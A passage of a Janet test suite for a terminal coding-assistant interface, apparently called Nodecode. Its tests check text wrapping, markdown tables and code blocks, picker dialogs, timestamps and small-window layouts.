  (put lay/scope :now-ms 1500)
  (each w (range 18 28)
    (def rows (map string/trim ((lay/llines-rows @[(lay/run-tail-lline row w :role [:prose 2])] w) 1)))
    (def said (string/format "%d: %q" w rows))
    (check (not (find |(string/has-suffix? "↑ 1" $) rows)) (string "never `↑ 1' over `line': " said))
    (check (not (find |(string/has-prefix? "·" $) rows)) (string "a row ends on its ` · ', never starts on it: " said)))
  (put lay/scope :now-ms nil))

(deftest "a stopped call's row too narrow for its fewest parts wraps them, never a part a wider window drops"
  (def row (table :kind :tool-call :tool-name "eval" :tool-args "{\"code\":\"(sleep 6)\"}" :tool-status "stopped"
                  :text "" :started-ms 1000 :ended-ms 4000))
  (put lay/scope :now-ms nil)
  (def wide (map string/trim ((lay/llines-rows @[(lay/run-tail-lline row 40 :role [:prose 2])] 40) 1)))
  (check (not (string/find "line" (string/join wide " "))) (string/format "40 drops the count: %q" wide))
  (each w (range 18 40)
    (def rows (map string/trim ((lay/llines-rows @[(lay/run-tail-lline row w :role [:prose 2])] w) 1)))
    (def said (string/format "%d: %q" w rows))
    (check (not (string/find "line" (string/join rows " "))) (string "no count narrower than 40: " said))
    (check (<= (length rows) 2) (string "at most two rows: " said))))

(deftest "markdown: a wrapped grid keeps a short cell whole beside a long column that wraps either way"
  # `项目甲' (6 columns) stays on one row at 80-140 columns rather than
  # `项目' over `甲', and `In Progress' beside a long description.
  (def zh (string "| 名称 | Link | 备注 |\n|---|---|---|\n"
                  "| 项目甲 | https://example.com/a/very/long/path/that/keeps/going/and/going/index.html?query=1 | 这是第一个项目的备注，内容详细完整，请及时查看确认。 |\n"
                  "| 项目乙 | https://example.com/docs/guide/advanced-configuration?query=1 | 这是第二个项目的备注，内容详细完整，请及时查看确认。 |"))
  (each w [60 80 100 140]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines zh :width w))))
    (def shown (string/join texts "\n"))
    (check (all |(string/find "│" $) texts) (string w ": a grid\n" shown))
    # At 60 keeping them whole would cost each row one more: they wrap.
    (when (> w 60)
      (each name ["项目甲" "项目乙"]
        (check (some |(string/find name $) texts) (string w ": " name " whole\n" shown)))))
  (def en (string "| Name | Owner | Status | Description |\n|---|---|---|---|\n"
                  "| Alpha Node | Jane Smith | In Progress | Handles all inbound routing for the eastern region and its failover links to the backup site |\n"
                  "| Beta Node | John Doe | Done | Archived |"))
  (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines en :width 120))))
  (def shown (string/join texts "\n"))
  (each cell ["Alpha Node" "Jane Smith" "In Progress"]
    (check (some |(string/find cell $) texts) (string "120: " cell " whole\n" shown))))

(deftest "the landing's /profile row keeps the whole profile name at 32-40 columns, its folder going first"
  (def name (first (string/split " · " ((first (paint/home-meta-rows 200)) 1))))
  (for w 32 41
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "mock" "model" "m1" "effort" "medium"})
    (frame/update model (msg/window-size w 20))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def row (find |(string/find "/profile " $) rows))
    (def said (string/format "%dx20:\n%s" w (string/join rows "\n")))
    (check row (string "the /profile row shows at " said))
    (when row
      (def value (string/trim (string/slice row (+ (string/find "/profile" row) (length "/profile")))))
      (check (string/has-prefix? name value) (string/format "%d: %q starts with %q" w value name)))))

(deftest "the landing under 12 rows or 32 columns draws its version and tip, not a blank screen"
  (each [w h] [[80 11] [40 11] [30 10] [31 12] [80 8]]
    (def model (m/make-model :session-id "s-1"))
    (put model :target @{"provider" "mock" "model" "m1" "effort" "medium"})
    (frame/update model (msg/window-size w h))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def said (string/format "%dx%d:\n%s" w h (string/join rows "\n")))
    (check (find |(string/find "Tip " $) rows) (string "the tip shows at " said))
    (check (find |(peg/find ~(* "v" :d+ "." :d+) $) rows) (string "the version shows at " said))
    # A cut tip ends on a whole word of it.
    (def tip (string/trim (find |(string/find "Tip " $) rows)))
    (def words (mapcat |(string/split " " (string/join $)) paint/home-tips))
    (def shown (string/split " " (string/trimr (string/slice tip 4) "…")))
    (check (find |(= $ (last shown)) words) (string/format "%dx%d: %q ends on a whole word" w h tip))))

(deftest "letters typed into a list with no search are said aside, and the Enter after them picks nothing"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 80 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (defn press [code &opt md] (frame/update model (msg/key code :mod (or md 0))))
  (var picked nil)
  (dialog/open-picker-dialog model "Export as Markdown"
                             [(dialog/picker-row :label "This folder" :value 1) (dialog/picker-row :label "Somewhere else" :value 2)]
                             (fn [m v] (set picked v) nil))
  (press "u" msg/mod-ctrl)
  (each c ["/" "c" "l" "e" "a" "r"] (press c))
  (check (string/find "takes no typing: esc closes it" (screen)) (screen))
  (press :enter)
  (check (nil? picked) "the Enter that ends the typing picks no row")
  (check (dialog/current model) "the list stays open")
  (check (string/find "takes no typing" (screen)) "and says why again")
  (press :enter)
  (check (= 1 picked) "an Enter on its own picks the highlighted row")
  # Moving through the list first makes the Enter a choice again.
  (set picked nil)
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1) (dialog/picker-row :label "Two" :value 2)]
                             (fn [m v] (set picked v) nil))
  (press "x")
  (press :down)
  (press :enter)
  (check (= 2 picked) "an arrow after the typing gives Enter back"))

(deftest "markdown: a wrapped grid wraps short cells rather than make the long column twice as tall"
  # At 60 columns `In Progress' and `Jane Smith' may wrap: kept whole
  # they pushed the description to 11 columns and 7 rows.
  (def en (string "| Name | Status | Owner | Description |\n|---|---|---|---|\n"
                  "| Alpha Node | In Progress | Jane Smith | Handles the primary ingestion pipeline for all incoming events |\n"
                  "| Beta | Done | Li | Short |"))
  (each w [50 56 60]
    (def lines (md/markdown-llines en :width w))
    (def texts (map |($ :text) lines))
    (def alpha (find-index |(string/find "Alpha" $) texts))
    (def rule (and alpha (+ alpha (find-index |($ :rule) (array/slice lines alpha)))))
    (check (and alpha rule (<= (- rule alpha) 4))
           (string w ": the Alpha row takes at most 4 rows\n" (string/join texts "\n")))))

(deftest "a list with no search, typed into on a narrow window, still says what to do: esc, then type in the composer"
  (each [w h said] [[56 18 "No typing here: esc, then type in the composer"] [40 16 "esc, then type in the composer"]
                    [30 10 "No typing here: esc"]]
    (def model (m/make-model :session-id "s-1"))
    (frame/update model (msg/window-size w h))
    (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
    (dialog/open-picker-dialog model "Reasoning effort"
                               [(dialog/picker-row :label "Default" :value 1) (dialog/picker-row :label "High" :value 2)]
                               (fn [m v] nil))
    (frame/update model (msg/key "o" :text "o"))
    (check (string/find said (screen)) (string/format "%dx%d says %q whole:\n%s" w h said (screen)))
    (frame/update model (msg/key :escape))))

(deftest "a dialog's subtitle on a narrow window wraps a model id at its slash and a fact's address whole, never inside a word"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 30 10))
  (defn screen [] (map |(string/trim (mouse/plain-frame-row $)) (frame/compose-frame model)))
  (dialog/open-picker-dialog model "Reasoning effort"
                             [(dialog/picker-row :label "Default" :value 1) (dialog/picker-row :label "High" :value 2)]
                             (fn [m v] nil) :subtitle "acmecorp/large-model-name-5-5")
  (def rows (screen))
  (check (find |(= $ "acmecorp/") rows) (string/join rows "\n"))
  (check (find |(= $ "large-model-name-5-5") rows) (string/join rows "\n"))
  (frame/update model (msg/key :escape))
  (dialog/open-picker-dialog model "Facts"
                             [(dialog/picker-row :label "Through proxy http://127.0.0.1:44485 · TLS 1.3 to it" :heading true :wrap true)]
                             nil)
  (def rows (screen))
  (check (find |(string/find "127.0.0.1:" $) rows) (string/join rows "\n"))
  (frame/update model (msg/key :escape)))

(deftest "a Backspace or ctrl+u fixing letters typed into a list with no search keeps the Enter after them from picking"
  (def model (m/make-model :session-id "s-1"))
  (frame/update model (msg/window-size 100 24))
  (defn screen [] (string/join (map mouse/plain-frame-row (frame/compose-frame model)) "\n"))
  (defn press [code &opt md] (frame/update model (msg/key code :mod (or md 0))))
  (var picked nil)
  (each fix [[:backspace 0] ["u" msg/mod-ctrl] ["w" msg/mod-ctrl] [:left 0] [:delete 0]]
    (dialog/open-picker-dialog model "Export as Markdown"
                               [(dialog/picker-row :label "This folder" :value 1) (dialog/picker-row :label "Somewhere else" :value 2)]
                               (fn [m v] (set picked v) nil))
    (each c ["/" "c" "l" "e" "a"] (press c))
    (press ;fix)
    (press :enter)
    (check (nil? picked) (string/format "%j then Enter picks no row" fix))
    (check (string/find "takes no typing" (screen)) (string/format "%j: the hint says why" fix))
    (press :escape))
  (dialog/open-picker-dialog model "Pick" [(dialog/picker-row :label "One" :value 1) (dialog/picker-row :label "Two" :value 2)]
                             (fn [m v] (set picked v) nil))
  (press "x") (press :backspace) (press :down) (press :enter)
  (check (= 2 picked) "an arrow after them still gives Enter back"))

(deftest "markdown: a wrapped grid's Alpha row takes 3 rows from 54 columns up, never more as the window widens"
  # The room went in proportion to each column's excess and a short
  # cell was kept whole against that: at 54 `In Progress' stayed whole
  # and the description took 4 rows, at 56-62 it wrapped and took 3.
  (def en (string "| Name | Status | Owner | Description |\n|---|---|---|---|\n"
                  "| Alpha Node | In Progress | Jane Smith | Handles the primary ingestion pipeline for all incoming events |\n"
                  "| Beta | Done | Li | Short |"))
  (var was math/inf)
  (each w (range 50 82)
    (def lines (md/markdown-llines en :width w))
    (def texts (map |($ :text) lines))
    (def alpha (find-index |(string/find "Alpha" $) texts))
    (def rule (+ alpha (find-index |($ :rule) (array/slice lines alpha))))
    (def tall (- rule alpha))
    (def shown (string/join texts "\n"))
    (check (<= tall was) (string/format "%d: %d rows, more than %d at a narrower window\n%s" w tall was shown))
    (when (>= w 54) (check (<= tall 3) (string/format "%d: the Alpha row takes %d rows\n%s" w tall shown)))
    (when (>= w 64) (check (<= tall 2) (string/format "%d: the Alpha row takes %d rows\n%s" w tall shown)))
    (set was tall)))

(deftest "markdown: a wrapped grid's Alpha row takes 3 rows at 53 columns, the description filling its 22"
  # Wrapping `In Progress' leaves the description 22 columns, exactly
  # `ingestion pipeline for': the wrap broke a row one word early when a
  # word ended on its last column, so the row took 4.
  (def en (string "| Name | Status | Owner | Description |\n|---|---|---|---|\n"
                  "| Alpha Node | In Progress | Jane Smith | Handles the primary ingestion pipeline for all incoming events |\n"
                  "| Beta | Done | Li | Short |"))
  (def lines (md/markdown-llines en :width 53))
  (def texts (map |($ :text) lines))
  (def alpha (find-index |(string/find "Alpha" $) texts))
  (def rule (+ alpha (find-index |($ :rule) (array/slice lines alpha))))
  (check (= 3 (- rule alpha)) (string "the Alpha row takes 3 rows\n" (string/join texts "\n"))))

(deftest "layout: a transcript word that ends on the row's last text column stays on that row"
  # 79 columns leave a prose row 75 for its words: `early.' ends on the
  # 75th, and went down a row, the quote taking 3 rows where 2 fit.
  (def t "Cloud costs should be reviewed every month to catch unused resources early. Tagging each instance with an owner makes accountability much simpler.")
  (def [_ plains facts] (lay/lline-rows (lay/lline :text t :role :prose) 79))
  (check (= 2 (length plains)) (string/format "two rows: %j" plains))
  (check (string/has-suffix? "resources early." (first plains)) (string/format "the first row ends on `early.': %j" plains))
  (check (= " " ((facts 1) :continues)) "the copy puts the blank the wrap took out back"))

(deftest "a 6-row session window heads its first row with the header, never a blank"
  # Six rows hold the header over the band's one row only without the
  # blanks around it: the column dropped its top, the header with it, and
  # left the blank under it as the first row.
  (each w [80 30]
    (def model (m/make-model :session-id "s"))
    (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "hi there" :text-rev 0})
    (put model :transcript-dirty true)
    (put model :session-title "Tea time")
    (frame/update model (msg/window-size w 6))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (string/find "Tea time" (rows 0)) (string/format "%dx6: the header on the first row: %q" w rows))
    (check (string/find "hi there" (rows 1)) (string/format "%dx6: the band under it: %q" w rows))
    (check (string/find ">" (rows 3)) (string/format "%dx6: the composer where it was: %q" w rows))
    (frame/update model (msg/window-size w 7))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (check (and (string/find "Tea time" (rows 0)) (= "" (string/trim (rows 1)))) (string/format "%dx7: the header keeps its blank: %q" w rows))))

(deftest "markdown: a list in a blockquote draws its marks and hangs under its words"
  (def ls (md/markdown-llines "> - First quoted item that is rather long and wraps around\n> - Second\n> plain" :width 30))
  (def rows (map string/trimr ((lay/llines-rows ls 30) 1)))
  (check (string/find "▌ • First quoted item" (rows 0)) (string "the bullet drawn after the bar:\n" (string/join rows "\n")))
  (check (not (some |(string/find "- " $) rows)) "no raw '- ' mark is left")
  (defn col [row word] (uitext/display-width (string/slice row 0 (string/find word row))))
  (check (and (string/find "▌" (rows 1)) (= (col (rows 0) "First") (col (rows 1) "is"))) (string "a wrapped item hangs under its words, the bar kept:\n" (string/join rows "\n")))
  (check (string/find "▌ plain" (last rows)) "plain quoted text stays as it was"))

(deftest "transcript: a tab stands at its tab stop: 4 columns in a code block, 8 in a call's output"
  (def code (map |($ :text) (md/markdown-llines "```go\nfunc main() {\n\tfmt.Println(\"hi\")\n}\n```" :width 60)))
  (check (find |(= `    fmt.Println("hi")` $) code) (string/format "the tab indents 4 columns: %q" code))
  (def out (map |($ :text) (lay/tool-output-llines @{:kind :tool-call :text "name\tsize\tdate\nalpha\t12\tmon\nbeta-long-name\t3\ttue"} 100)))
  (check (deep= @["name    size    date" "alpha   12      mon" "beta-long-name  3       tue"] out)
         (string/format "the columns line up at 8-column stops: %q" out))
  (check (= "ab  c\n    é   x" (uitext/expand-tabs "ab\tc\n\té\tx" 4)) "stops count columns from each line's start"))

(deftest "transcript: a reply that opens with a code block carries its time on the block's label row"
  (each src ["```go\nfunc main() {}\n```\nok" "```\nplain code\n```"]
    (def rows ((lay/llines-rows (lay/stamp-transcript-llines (md/markdown-llines src :width 60) "5:51 PM" 60) 60) 1))
    (check (not (some |(= "5:51 PM" (string/trim $)) rows)) (string "no row holds only the time:\n" (string/join rows "\n")))
    (check (and (string/find "▌" (rows 0)) (string/has-suffix? "5:51 PM" (string/trimr (rows 0))))
           (string "the time at the right of the label row:\n" (string/join rows "\n")))))

(deftest "markdown: a code fence in a blockquote is a code slab after the quote bar, no backticks shown"
  (def ls (md/markdown-llines "said:\n\n> ```python\n> x = 1\n> ```\nafter" :width 40))
  (def rows (map string/trimr ((lay/llines-rows ls 40) 1)))
  (check (not (some |(string/find "```" $) rows)) (string "no raw fence is drawn:\n" (string/join rows "\n")))
  (def code (find |(string/find "x = 1" ($ :text)) ls))
  (check (and code (= :code (code :role))) (string/format "the body is code: %q" code))
  (check (find |(= "▌ ▌ x = 1" (string/trim $)) rows) (string "the slab stands after the quote's bar:\n" (string/join rows "\n")))
  (check (= 5 (get-in code [:ground 1])) (string/format "its ground starts past the quote's bar: %q" (code :ground)))
  (check (= "after" (string/trim (last rows))) "the text after the quote is prose again"))

(deftest "markdown: a table shown as records keeps its cells' links, bold and code on every value row"
  (def ls (md/markdown-table-llines "| Name | Command | Docs | Status |" "|---|---|---|---|"
            ["| **Core** | `npm run build --workspace=packages/core` | [Build guide](https://example.com/docs/build-guide-for-packages) | ok |"
             "| Utils | x | https://docs.example.com/a/very/long/path/for/wrapping | ok |"]
            :content-width 40))
  (def texts (map |($ :text) ls))
  (check (not (some |(string/find "│" $) texts)) (string "40 columns: records\n" (string/join texts "\n")))
  (defn styled [piece]
    (seq [l :in ls s :in (l :spans) :when (= piece (string/slice (l :text) (s :start) (s :end)))] s))
  (check (find |(= :inline-strong ($ :tone)) (styled "Core")) (string/format "Core is bold: %q" (styled "Core")))
  (check (find |(= :inline-code ($ :tone)) (styled "--workspace=packages/core"))
         "the command's wrapped row keeps the code tone")
  (check (find |(and (= :link ($ :tone)) (= "https://example.com/docs/build-guide-for-packages" ($ :link))) (styled "Build guide"))
         (string/format "Build guide is a link to its target: %q" (styled "Build guide")))
  (def url "https://docs.example.com/a/very/long/path/for/wrapping")
  (def url-rows (filter |(or (string/find "docs.example" ($ :text)) (string/find "wrapping" ($ :text))) ls))
  (check (= 2 (length url-rows)) (string/format "the bare URL wraps over two rows: %q" (map |($ :text) url-rows)))
  (each l url-rows
    (check (find |(= url ($ :link)) (l :spans)) (string/format "each URL row is a link: %q" (l :text)))))

(deftest "markdown: Go's func, Kotlin's fun and Swift's func are keywords in their code blocks"
  (defn tone-of [src word]
    (def l (find |(string/find word ($ :text)) (md/markdown-llines src :width 60)))
    (def at (string/find word (l :text)))
    (get (find |(= at ($ :start)) (l :spans)) :tone))
  (check (= :syntax-keyword (tone-of "```go\nfunc main() {\n}\n```" "func")) "go: func")
  (check (= :syntax-keyword (tone-of "```kotlin\nfun main() {\n}\n```" "fun")) "kotlin: fun")
  (check (= :syntax-keyword (tone-of "```swift\nfunc main() {\n}\n```" "func")) "swift: func")
  (check (not= :syntax-keyword (tone-of "```js\nfunc(1)\n```" "func")) "js: a func call stays a function name"))

(deftest "under NO_COLOR a link still carries its OSC-8 target, so the terminal can open it"
  (def env (seq [k :in ["NO_COLOR" "TERM"]] [k (os/getenv k)]))
  (defer (do (each [k v] env (os/setenv k v)) (theme/set-color-profile! :none))
    (os/setenv "NO_COLOR" "1")
    (os/setenv "TERM" "xterm-256color")
    (theme/set-color-profile! :auto)
    (def row (string/join ((lay/llines-rows (md/markdown-llines "- [Docs](https://example.com/alpha/docs)" :width 60) 60) 0) "\n"))
    (check (= :none (theme/effective-color-profile)) "NO_COLOR takes the colour away")
    (check (string/find "\e]8;;https://example.com/alpha/docs\e\\" row) (string/format "the link keeps its target: %q" row))
    (os/setenv "TERM" "dumb")
    (theme/set-color-profile! :auto)
    (def dumb (string/join ((lay/llines-rows (md/markdown-llines "- [Docs](https://example.com/alpha/docs)" :width 60) 60) 0) "\n"))
    (check (not (string/find "\e]8;;" dumb)) (string/format "a dumb terminal gets no escapes: %q" dumb))))

(deftest "markdown: a wrapped code line goes on under its own first word, never leaving a row of blanks"
  (def src "```go\nfunc main() {\n\tfor _, item := range items {\n\t\tfmt.Println(index, item)\n\t\tsomeVeryLongFunctionNameHere(argument)\n\t}\n}\n```")
  (defn col [row i] (uitext/display-width (string/slice row 0 i)))
  (each w [24 26 30 34]
    (def rows (map |(string/trimr (mouse/plain-frame-row $)) ((lay/llines-rows (md/markdown-llines src :width w) w) 1)))
    (def shown (string w ":\n" (string/join rows "\n")))
    # (The slab's last row, the closing fence's, is blank by design.)
    (check (not (some |(empty? (string/trim (string/replace-all "↦" "" (string/replace-all "▌" "" $)))) (array/slice rows 0 -2)))
           (string "no row holds only the indent: " shown))
    (def at (find-index |(string/find "fmt" $) rows))
    (check (string/find "▌         fmt" (rows at)) (string "fmt starts its own row at its indent: " shown))
    (def next-row (rows (inc at)))
    (when (string/find "↦" next-row)
      (def first-word (do (var i (+ (string/find "↦" next-row) (length "↦"))) (while (= 32 (in next-row i)) (++ i)) (col next-row i)))
      (check (= (col (rows at) (string/find "fmt" (rows at))) first-word) (string "the continuation stands under fmt: " shown)))))

(deftest "an 8-row session window shows as many rows of the reply as a 7-row one"
  # At 8 rows one band row was left past the chrome, so the header kept
  # both its blanks and the band had one row; at 7 it had two.
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "list" :text-rev 0})
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "assistant" :text "- alpha-one\n- beta-two\n- gamma-three\n- delta-four" :text-rev 0})
  (put model :transcript-dirty true)
  (put model :session-title "Tea time")
  (defn shown [h]
    (frame/update model (msg/window-size 60 h))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    [(count (fn [r] (some (fn [word] (string/find word r)) ["alpha" "beta" "gamma" "delta"])) rows) rows])
  (var last-n 0)
  (each h [6 7 8 9 10]
    (def [n rows] (shown h))
    (check (>= n last-n) (string/format "60x%d shows no fewer reply rows than a shorter window (%d < %d): %q" h n last-n rows))
    # Its blanks are lent where they show more of the reply: it heads the window then.
    (check (some |(string/find "Tea time" (rows $)) [0 1]) (string/format "60x%d: the header where it belongs: %q" h rows))
    (set last-n n)))

(deftest "a dated stamp stands beside a message's first row only where the row's words keep half its columns"
  (def src "calc.py defines a function add(a, b) that returns their sum, and nothing else.")
  (defn first-row [clock width]
    (first ((lay/llines-rows (lay/stamp-transcript-llines (md/markdown-llines src :width width) clock width) width) 1)))
  # A 44-column window wraps transcript rows at 40.
  (def narrow (first-row "Mon 14 Dec, 2:15 AM" 40))
  (check (not (string/find "Mon 14 Dec" narrow)) (string "no dated stamp at 40: " narrow))
  (check (string/find "calc.py defines a function" narrow) (string "the row filled with words: " narrow))
  (check (string/find "2:15 AM" (first-row "2:15 AM" 40)) "a time alone still fits at 40")
  # At 60 the date would leave `calc.py defines a function', just under
  # half the row; at 64 the words beside it fill more than half.
  (def wide (first-row "Mon 14 Dec, 2:15 AM" 64))
  (check (string/find "Mon 14 Dec, 2:15 AM" wide) (string "at 64 the date stands: " wide)))

(deftest "a short session window shows no fewer rows of the reply as it grows, its summary under them or not"
  # At 10 rows the band's three showed the reply's last row over its
  # summary, where 9 rows showed its last two.
  (def model (m/make-model :session-id "s"))
  (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "table" :text-rev 0})
  (array/push (get-in model [:state :tail-rows])
              @{:kind :text :role "assistant" :text-rev 0
                :text "Here:\n\n- A alpha-one\n- B beta-two\n- C gamma-three\n- D delta-four\n- E epsilon-five\n- F zeta-six\n- G eta-seven\n- H theta-eight"})
  (array/push (get-in model [:state :tail-rows])
              @{:kind :finish-divider :text "" :outcome "completed" :worked @{:outcome "completed" :elapsed-ms 2900 :usage {:input 6100}}})
  (put model :transcript-dirty true)
  (put model :session-title "Tea time")
  (var last-n 0)
  (each h [7 8 9 10 11 12 13]
    (frame/update model (msg/window-size 60 h))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def n (count (fn [r] (peg/match '(* (any " ") "• " (range "AH") " ") r)) rows))
    (check (>= n last-n) (string/format "60x%d shows no fewer reply rows than a shorter window (%d < %d): %q" h n last-n rows))
    (check (some |(string/find "Tea time" $) rows) (string/format "60x%d: the header stays: %q" h rows))
    (set last-n n)))

(deftest "markdown: a table stands a blank row apart from the list or quote after it, in grid and in record form"
  (def src (string "| Key | Region | Owner | Status | Latency ms | Notes |\n|---|---|---|---|---|---|\n"
                   "| 2 | us-east-1 | team-identity | ok | 12 | none |\n"
                   "1. First item with a link\n> Quote: end"))
  (each w [120 40]
    (def texts (map |($ :text) (filter |(not ($ :rule)) (md/markdown-llines src :width w))))
    (def at (find-index |(string/find "First item" $) texts))
    (check (and at (pos? at) (= "" (string/trim (texts (dec at)))))
           (string/format "%d: a blank row before the list: %q" w texts))
    (check (string/find "none" (texts (- at 2))) (string/format "%d: the table's last row just above: %q" w texts))))

(deftest "a dated stamp stands beside a first row only where the words that land on it keep half its columns"
  (def clock "Mon 14 Dec, 2:15 AM")
  (each src ["I added `subtract(a, b)` to calc.py with the same style as add."
             "Read calc.py and tell me in two sentences what it does."
             "Write a markdown explainer about tables."]
    (for w 40 61
      (def row (first ((lay/llines-rows (lay/stamp-transcript-llines (md/markdown-llines src :width w) clock w) w) 1)))
      (def room (- w ((theme/body-gutter :prose) 2) theme/transcript-right-padding))
      (when-let [at (string/find clock row)]
        (def words (string/trim (string/slice row 0 at)))
        (check (>= (uitext/display-width words) (div room 2))
               (string/format "%d: %q beside the date" w row)))))
  # The 50-column window of the report: no `I added' alone before the date.
  (def row (first ((lay/llines-rows (lay/stamp-transcript-llines (md/markdown-llines "I added subtract(a, b) to calc.py with the same style." :width 46) clock 46) 46) 1)))
  (check (not (string/find clock row)) (string "46: the row keeps its words: " row)))

(deftest "a prompt added to the running turn says so by its clock once a round takes it, the turn's own prompt not"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (frame/update model (msg/window-size 100 30))
  (defn fact [kind payload] @{:type :gateway-frame :frame {"payload" {"type" "session_stream_event" "frame"
                                {"event" {"type" kind "payload" payload
                                          "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:01.000Z"}}}}}})
  (defn screen [] (frame/update model (msg/tick)) (map mouse/plain-frame-row (frame/compose-frame model)))
  (frame/update model (fact "turn.input_committed" {"content" "Run sleep 5 then say done" "disposition" "started" "role" "user"}))
  (frame/update model (fact "turn.started" {"model" "m1" "provider" "mock"}))
  (frame/update model (fact "turn.input_committed" {"content" "also say ok after" "disposition" "steered" "role" "user" "kind" "steer"}))
  (frame/update model (fact "turn.completed" {"rounds" 1}))
  (def rows (screen))
  (def steer (find |(string/find "also say ok after" $) rows))
  (def first-prompt (find |(string/find "Run sleep 5 then say done" $) rows))
  (check (and steer (string/find "added while it ran ·" steer)) (string/format "the steer says it joined: %q" steer))
  (check (and first-prompt (not (string/find "added while it ran" first-prompt))) (string/format "the turn's prompt: %q" first-prompt)))

(deftest "a prompt added to the running turn keeps a short mark and its clock on a narrow window"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (defn fact [kind payload] @{:type :gateway-frame :frame {"payload" {"type" "session_stream_event" "frame"
                                {"event" {"type" kind "payload" payload
                                          "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:01.000Z"}}}}}})
  (frame/update model (msg/window-size 100 30))
  (frame/update model (fact "turn.input_committed" {"content" "Run sleep 5 then say done" "disposition" "started" "role" "user"}))
  (frame/update model (fact "turn.started" {"model" "m1" "provider" "mock"}))
  (frame/update model (fact "turn.input_committed" {"content" "also say ok after" "disposition" "steered" "role" "user" "kind" "steer"}))
  (frame/update model (fact "turn.completed" {"rounds" 1}))
  (each w [44 50 56 60 64 66]
    (frame/update model (msg/window-size w 40))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def steer (find |(string/find "also say ok after" $) rows))
    (def first-prompt (find |(string/find "Run sleep 5 then say done" $) rows))
    (check (and steer (string/find "added" steer) (peg/find ~(* :d ":" :d :d) steer))
           (string/format "%d: the steer keeps its mark and clock: %q" w steer))
    (check (and first-prompt (not (string/find "added" first-prompt)))
           (string/format "%d: the turn's prompt: %q" w first-prompt))))

(deftest "a prompt added to the running turn keeps its bare mark where its clock no longer fits"
  (def model (m/make-model :session-id "s-1"))
  (put model :target @{"provider" "mock" "model" "m1" "effort" "off"})
  (defn fact [kind payload] @{:type :gateway-frame :frame {"payload" {"type" "session_stream_event" "frame"
                                {"event" {"type" kind "payload" payload
                                          "metadata" {"turn_id" "t1" "occurred_at" "2026-01-01T10:00:01.000Z"}}}}}})
  (frame/update model (msg/window-size 100 30))
  (frame/update model (fact "turn.input_committed" {"content" "Run sleep 4 then say done" "disposition" "started" "role" "user"}))
  (frame/update model (fact "turn.started" {"model" "m1" "provider" "mock"}))
  (frame/update model (fact "turn.input_committed" {"content" "also add the word banana" "disposition" "steered" "role" "user" "kind" "steer"}))
  (frame/update model (fact "turn.assistant_message_completed" {"blocks" [{"type" "text" "text" "done banana"}] "role" "assistant"}))
  (frame/update model (fact "turn.completed" {"rounds" 1}))
  (each [w h] [[40 20] [40 16] [44 20]]
    (frame/update model (msg/window-size w h))
    (frame/update model (msg/tick))
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def steer (find |(string/find "also add the word banana" $) rows))
    (def first-prompt (find |(string/find "Run sleep 4 then say done" $) rows))
    (check (and steer (string/has-suffix? "added" (string/trimr steer)))
           (string/format "%dx%d: the steer keeps its mark: %q" w h steer))
    (check (and first-prompt (not (string/find "added" first-prompt)))
           (string/format "%dx%d: the turn's prompt: %q" w h first-prompt))))

(deftest "transcript: a reply that opens with a list carries its time on the list's first row"
  (each src ["1. In the 1830s and 1840s, telegraph systems laid the groundwork for sending text over wires.\n2. Next"
             "- A bullet that opens the reply\n- Another"]
    (def rows ((lay/llines-rows (lay/stamp-transcript-llines (md/markdown-llines src :width 100) "5:55 AM" 100) 100) 1))
    (check (not (some |(= "5:55 AM" (string/trim $)) rows)) (string "no row holds only the time:\n" (string/join rows "\n")))
    (check (string/has-suffix? "5:55 AM" (string/trimr (rows 0)))
           (string "the time at the right of the first item's row:\n" (string/join rows "\n")))))

(deftest "a draft of several lines on a 14-18 row window leaves the band the reply and its summary"
  # The composer's cap left the band a single `↑ N lines above' row at
  # 14 and 15 rows, where 13 rows showed the whole turn.
  (each h [14 15 16 17 18]
    (def model (m/make-model :session-id "s"))
    (array/push (get-in model [:state :tail-rows]) @{:kind :text :role "user" :text "say hi" :text-rev 0})
    (array/push (get-in model [:state :tail-rows])
                @{:kind :text :role "assistant" :text-rev 0
                  :text "Hi! I'm Nodecode, a coding assistant working in your terminal. What would you like to work on today in this repository?"})
    (array/push (get-in model [:state :tail-rows])
                @{:kind :finish-divider :text "" :outcome "completed" :worked @{:outcome "completed" :elapsed-ms 800 :usage {:input 5100}}})
    (put model :transcript-dirty true)
    (put model :session-title "say hi")
    (frame/update model (msg/window-size 80 h))
    (editor/insert (model :editor) "L1\nL2\nL3\nL4\nL5")
    (frame/render-state model)
    (def rows (map mouse/plain-frame-row (frame/compose-frame model)))
    (def said (string/format "80x%d: %q" h rows))
    (check (find |(string/find "Hi! I'm Nodecode" $) rows) (string "the reply's first row: " said))
    (check (find |(string/find "What would you like" $) rows) (string "the reply's last row: " said))
    (check (find |(string/find "Worked for 0.8s" $) rows) (string "its summary: " said))
    (check (find |(string/find "L5" $) rows) (string "the caret's line: " said))))

(deftest "markdown: a record's labels stay whole on one row with their values where both fit side by side"
